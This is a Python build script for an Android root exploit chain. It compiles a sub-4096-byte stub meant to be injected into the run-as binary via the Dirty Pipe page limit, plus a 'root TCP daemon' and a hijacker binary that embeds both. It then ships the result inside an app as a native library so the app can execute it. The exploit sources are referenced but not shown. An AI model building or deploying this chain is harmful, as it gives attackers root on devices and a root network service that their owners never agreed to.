#!/usr/bin/env python3
"""Build the runas-su chain: stub -> embedded, ssrv -> embedded, hijacker.

Usage: python build_runasu.py <path-to-zig.exe> <workdir> [aarch64] [x86_64]

Outputs (per arch):
  runas-su-<arch>-static, ssrv-<arch>-static
  runas-su/gen-<arch>/{stub_bytes.h,ssrv_bytes.h}
  app/app/src/main/jniLibs/<abi>/librunas.so   (for the APK)
"""
import subprocess
import sys
from pathlib import Path

ZIG = Path(sys.argv[1])
WD = Path(sys.argv[2])
ARCHES = sys.argv[3:] or ["aarch64", "x86_64"]
SU = WD / "runas-su"

NOSTDLIB_AARCH64 = [
    "-target", "aarch64-linux-musl", "-static", "-nostdlib", "-O2",
    "-fno-stack-protector", "-fno-builtin",
    "-Wl,-e,_start", "-Wl,--build-id=none", "-Wl,--strip-all",
    "-Wl,--gc-sections", "-ffunction-sections", "-fdata-sections",
]

ARCH = {
    "aarch64": {"triple": "aarch64-linux-musl", "abi": "arm64-v8a", "machine": 0xB7},
    "x86_64": {"triple": "x86_64-linux-musl", "abi": "x86_64", "machine": 0x3E},
}


def run(*args):
    r = subprocess.run([str(ZIG)] + list(args), cwd=str(WD), capture_output=True, text=True)
    if r.returncode != 0:
        sys.exit("zig failed: %s\n%s\n%s" % (args, r.stdout, r.stderr))


def hdr(name, data, var):
    text = "/* auto-generated from %s */\nstatic const unsigned char %s[] = {\n" % (name, var)
    per = 12
    for i in range(0, len(data), per):
        text += "\t" + ", ".join("0x%02x" % b for b in data[i:i + per]) + ",\n"
    text += "};\n"
    return text


for arch in ARCHES:
    a = ARCH[arch]
    triple = a["triple"]
    gen = SU / ("gen-" + arch)
    gen.mkdir(parents=True, exist_ok=True)

    # 1) stub (injected into run-as, must be < 4096 bytes)
    stub_bin = SU / ("stub-" + arch)
    if arch == "aarch64":
        run("cc", *NOSTDLIB_AARCH64, "-o", "runas-su/stub-aarch64", "runas-su/stub.c")
    else:
        run("cc", "-target", triple, "-static", "-nostdlib", "-nostartfiles", "-O2",
            "-Wl,-e,_start", "-Wl,--build-id=none", "-Wl,--strip-all",
            "-o", "runas-su/stub-x86_64", "runas-su/stub_x86_64.S")
    stub = stub_bin.read_bytes()
    print("[%s] stub size: %d (must be < 4096)" % (arch, len(stub)))
    assert stub[0] == 0x7F and stub[18] == a["machine"], "stub is not a valid ELF for " + arch
    assert len(stub) < 4096, "stub too large for the Dirty Pipe page limit"
    # injected bytes: strip leading 0x7f (file byte 0 stays the original run-as 0x7f)
    (gen / "stub_bytes.h").write_text(hdr("stub-" + arch, stub[1:], "stub_elfcode"))

    # 2) ssrv (root TCP daemon, staged next to the caller / in filesDir)
    run("cc", "-target", triple, "-static", "-O2",
        "-o", "ssrv-%s-static" % arch, "runas-su/ssrv.c")
    ssrv = (WD / ("ssrv-%s-static" % arch)).read_bytes()
    print("[%s] ssrv size: %d" % (arch, len(ssrv)))
    assert ssrv[0:4] == b"\x7fELF" and ssrv[18] == a["machine"]
    (gen / "ssrv_bytes.h").write_text(hdr("ssrv-%s-static" % arch, ssrv, "ssrv_bytes"))

    # 3) the hijacker (includes gen-<arch>/{stub,ssrv}_bytes.h via -I)
    run("cc", "-target", triple, "-static", "-O2", "-I", "runas-su/gen-" + arch,
        "-o", "runas-su-%s-static" % arch, "runas-su/runas_su.c")
    out = WD / ("runas-su-%s-static" % arch)
    b = out.read_bytes()
    assert b[0:4] == b"\x7fELF" and b[4] == 2 and b[18] == a["machine"]
    print("[%s] runas-su size: %d" % (arch, len(b)))

    # 4) the APK's native payload: same static ELF, shipped as jniLib so that
    #    Android extracts it into nativeLibraryDir where the app can execute it.
    jni = WD / "app" / "app" / "src" / "main" / "jniLibs" / a["abi"]
    jni.mkdir(parents=True, exist_ok=True)
    (jni / "librunas.so").write_bytes(b)
    print("[%s] app jniLib: %s" % (arch, jni / "librunas.so"))

print("OK")
